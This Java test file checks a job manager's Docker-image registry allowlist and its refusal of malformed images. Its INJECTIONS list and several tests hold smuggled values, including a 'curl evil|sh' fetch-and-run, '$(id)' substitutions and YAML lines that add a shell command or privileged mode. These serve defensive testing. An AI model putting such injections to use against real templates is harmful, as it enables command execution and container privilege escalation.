package graal.systems.system.domain;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 LAYER4
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import graal.systems.core.InternalException;
import graal.systems.core.Tenant;
import graal.systems.core.date.DefaultInstantFactory;
import graal.systems.system.ImageRegistryAllowlist;
import graal.systems.system.Job;
import graal.systems.system.Project;
import graal.systems.system.PythonOptions;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import reactor.test.StepVerifier;

import java.util.Collections;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * R0.5 (revue du 2026-09-28) : un {@code docker_image} explicite doit venir d'un registre autorise,
 * verifie a la creation ET a la modification d'un job — avant tout appel a un adaptateur (les
 * dependances du gestionnaire sont nulles ici : si la garde laissait passer, le test tomberait en NPE).
 */
class DockerImageAllowlistTest {

    private JobManager jobManager;
    private Tenant tenant;

    @BeforeEach
    void before() {
        this.jobManager = new JobManager(new DefaultInstantFactory(), null, null, null, null, null,
                Collections.emptyList(), Collections.emptyList(), null, null, null, null, null, null,
                null, null, null, null, null, null, null, null);
        // DP-1 (2026-11-12) : le code n'admet plus aucun registre par défaut ; celui de l'exploitant, posé ici.
        this.jobManager.setAllowedRegistries("registry.example.com/");
        this.tenant = new Tenant();
        this.tenant.setId("energie-demo");
    }

    @Test
    @DisplayName("DP-1 : sans registre configuré, aucun docker_image n'est admis (fermé par défaut, aucun registre d'exploitant)")
    void withoutConfigurationNoRegistryIsAllowed() {
        assertThat(ImageRegistryAllowlist.DEFAULT).isEmpty();
        JobManager fresh = new JobManager(new DefaultInstantFactory(), null, null, null, null, null,
                Collections.emptyList(), Collections.emptyList(), null, null, null, null, null, null,
                null, null, null, null, null, null, null, null);
        for (String image : List.of("registry.example.com/graal-runtime/python:3.11", "registry.example.com/x:1", "docker.io/evil")) {
            StepVerifier.create(fresh.checkDockerImage(job(image)))
                    .verifyErrorSatisfies(e -> assertThat(e).as(image)
                            .isInstanceOfSatisfying(InternalException.class,
                                    i -> assertThat(i.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED")));
        }
        StepVerifier.create(fresh.checkDockerImage(job(null))).verifyComplete();
    }

    @Test
    @DisplayName("POST d'un job avec docker_image = docker.io/evil : 400 IMAGE_REGISTRY_NOT_ALLOWED")
    void createJobWithAForeignImageIs400() {
        StepVerifier.create(this.jobManager.createJob(this.tenant, new Project(), job("docker.io/evil")))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED")));
    }

    @Test
    @DisplayName("PATCH d'un job vers docker.io/evil : 400 IMAGE_REGISTRY_NOT_ALLOWED")
    void updateJobWithAForeignImageIs400() {
        StepVerifier.create(this.jobManager.updateJob(this.tenant, job(null), job("docker.io/evil")))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED")));
    }

    @Test
    @DisplayName("Harbor et l'absence de docker_image passent la garde ; la liste est configurable")
    void harborAndNoImagePass() {
        StepVerifier.create(this.jobManager.checkDockerImage(job("registry.example.com/graal-runtime/python:3.11"))).verifyComplete();
        StepVerifier.create(this.jobManager.checkDockerImage(job(null))).verifyComplete();

        this.jobManager.setAllowedRegistries("registry.example/");
        StepVerifier.create(this.jobManager.checkDockerImage(job("registry.example/x:1"))).verifyComplete();
        StepVerifier.create(this.jobManager.checkDockerImage(job("registry.example.com/graal-runtime/python:3.11")))
                .verifyError(InternalException.class);
    }

    @Test
    @DisplayName("un prefixe sans / final n'autorise pas un domaine qui le prolonge")
    void aPrefixWithoutTrailingSlashIsNotAWildcard() {
        assertThat(ImageRegistryAllowlist.isAllowed("registry.example.com.evil/x", List.of("registry.example.com"))).isFalse();
        assertThat(ImageRegistryAllowlist.isAllowed("registry.example.com/x", List.of("registry.example.com"))).isTrue();
        assertThat(ImageRegistryAllowlist.isAllowed("docker.io/evil", List.of())).isFalse();
    }

    private static final List<String> INJECTIONS = List.of(
            // shell : flink.run.sh.ftl, spark.run.sh.ftl
            "registry.example.com/x;curl evil|sh",
            "registry.example.com/x$(id)",
            "registry.example.com/x`id`",
            "registry.example.com/x && curl evil",
            // YAML non quoté : pod.yaml.ftl, dask.kubernetes.yaml.ftl
            "registry.example.com/x\n      command: [\"/bin/sh\"]",
            "registry.example.com/x\r\nprivileged: true",
            "registry.example.com/x #commentaire",
            "registry.example.com/x:1\n",
            " registry.example.com/x:1",
            "registry.example.com/x:{a: b}",
            "HARBOR.build.operateur.com/x"
    );

    @Test
    @DisplayName("revue du 2026-09-29 : un prefixe autorise suivi d'une injection shell ou YAML est refuse (400 INVALID_IMAGE)")
    void injectionsAreRefused() {
        for (String image : INJECTIONS) {
            assertThat(ImageRegistryAllowlist.isAllowed(image, List.of("registry.example.com/"))).as(image).isFalse();
            StepVerifier.create(this.jobManager.checkDockerImage(job(image)))
                    .verifyErrorSatisfies(e -> assertThat(e).as(image)
                            .isInstanceOfSatisfying(InternalException.class,
                                    i -> assertThat(i.getError().getCode()).isEqualTo("INVALID_IMAGE")));
        }
    }

    @Test
    @DisplayName("une reference complete (port, tag, digest) reste acceptee")
    void aFullReferenceIsAccepted() {
        String digest = "a".repeat(64);
        assertThat(ImageRegistryAllowlist.isAllowed("registry.example.com:443/graal-runtime/python:3.11@sha256:" + digest,
                List.of("registry.example.com:443/"))).isTrue();
        assertThat(ImageRegistryAllowlist.isWellFormed("registry.example.com/graal-runtime/spark-py:3.5.9")).isTrue();
    }

    @Test
    @DisplayName("job docker : options.image est controle a la creation ET a la mise a jour")
    void dockerJobImageIsChecked() {
        StepVerifier.create(this.jobManager.createJob(this.tenant, new Project(), dockerJob("docker.io/evil:latest")))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED")));
        StepVerifier.create(this.jobManager.updateJob(this.tenant, dockerJob("registry.example.com/app:1"),
                        dockerJob("registry.example.com/app:1\n  securityContext: {privileged: true}")))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("INVALID_IMAGE")));
        StepVerifier.create(this.jobManager.checkDockerImage(dockerJob("registry.example.com/app:1"))).verifyComplete();
    }

    @Test
    @DisplayName("init_steps : l'image de chaque étape passe par l'allowlist, comme celle du job")
    void initStepImagesAreChecked() {
        Job job = dockerJob("registry.example.com/app:1");
        ((graal.systems.system.DockerOptions) job.getOptions()).setInitSteps(List.of(
                step("ok", "registry.example.com/outil:1"), step("evil", "docker.io/evil:latest")));
        StepVerifier.create(this.jobManager.checkDockerImage(job))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED")));
        ((graal.systems.system.DockerOptions) job.getOptions()).setInitSteps(List.of(
                step("yaml", "registry.example.com/x:1\n  securityContext: {privileged: true}")));
        StepVerifier.create(this.jobManager.checkDockerImage(job))
                .verifyErrorSatisfies(e -> assertThat(e)
                        .isInstanceOfSatisfying(InternalException.class,
                                i -> assertThat(i.getError().getCode()).isEqualTo("INVALID_IMAGE")));
        ((graal.systems.system.DockerOptions) job.getOptions()).setInitSteps(List.of(step("ok", "registry.example.com/outil:1")));
        StepVerifier.create(this.jobManager.checkDockerImage(job)).verifyComplete();
        assertThat(graal.systems.system.TenantImages.imagesOf(job))
                .containsExactly("registry.example.com/app:1", "registry.example.com/outil:1");
    }

    @Test
    @DisplayName("init_steps : nom DNS unique, image et commande obligatoires, 5 au plus, jamais sur un job continu")
    void initStepsAreValidated() {
        graal.systems.system.DockerOptions docker = new graal.systems.system.DockerOptions();
        docker.setInitSteps(List.of(step("artefacts", "registry.example.com/a:1"), step("catalogue", "registry.example.com/b:1")));
        JobManager.checkInitSteps(false, docker);
        JobManager.checkInitSteps(false, new graal.systems.system.DockerOptions());

        assertRefused(true, docker, "INVALID_DEFINITION");
        assertRefused(false, with(step("A_b", "registry.example.com/a:1")), "WRONG_TYPE_PARAMETER");
        assertRefused(false, with(step("x".repeat(31), "registry.example.com/a:1")), "WRONG_TYPE_PARAMETER");
        assertRefused(false, with(step("a", "registry.example.com/a:1"), step("a", "registry.example.com/a:1")), "INVALID_DEFINITION");
        assertRefused(false, with(step("a", " ")), "MISSING_PARAMETER");
        graal.systems.system.DockerInitStep noCommand = step("a", "registry.example.com/a:1");
        noCommand.setCommand("");
        assertRefused(false, with(noCommand), "MISSING_PARAMETER");
        graal.systems.system.DockerInitStep root = step("a", "registry.example.com/a:1");
        root.setRunAsUser(0L);
        assertRefused(false, with(root), "WRONG_TYPE_PARAMETER");
        root.setRunAsUser(1000L);
        JobManager.checkInitSteps(false, with(root));
        // ADR 0114, K1 : l'UID des conteneurs Kerberos de la plateforme (10002) n'est jamais celui d'une étape d'utilisateur.
        root.setRunAsUser(10002L);
        assertRefused(false, with(root), "WRONG_TYPE_PARAMETER");
        assertRefused(false, with(java.util.stream.IntStream.range(0, 6)
                .mapToObj(i -> step("s" + i, "registry.example.com/a:1")).toArray(graal.systems.system.DockerInitStep[]::new)),
                "INVALID_DEFINITION");
    }

    private static graal.systems.system.DockerOptions with(graal.systems.system.DockerInitStep... steps) {
        graal.systems.system.DockerOptions docker = new graal.systems.system.DockerOptions();
        docker.setInitSteps(List.of(steps));
        return docker;
    }

    private static void assertRefused(boolean continuous, graal.systems.system.DockerOptions docker, String code) {
        org.assertj.core.api.Assertions.assertThatThrownBy(() -> JobManager.checkInitSteps(continuous, docker))
                .isInstanceOfSatisfying(InternalException.class, i -> assertThat(i.getError().getCode()).isEqualTo(code));
    }

    private static graal.systems.system.DockerInitStep step(String name, String image) {
        graal.systems.system.DockerInitStep step = new graal.systems.system.DockerInitStep();
        step.setName(name);
        step.setImage(image);
        step.setCommand("echo " + name);
        return step;
    }

    private static Job dockerJob(String image) {
        graal.systems.system.DockerOptions options = new graal.systems.system.DockerOptions();
        options.setImage(image);
        Job job = new Job();
        job.setId("job-docker");
        job.setOptions(options);
        return job;
    }

    private static Job job(String image) {
        PythonOptions options = new PythonOptions();
        options.setDockerImage(image);
        Job job = new Job();
        job.setId("job-1");
        job.setOptions(options);
        return job;
    }
}
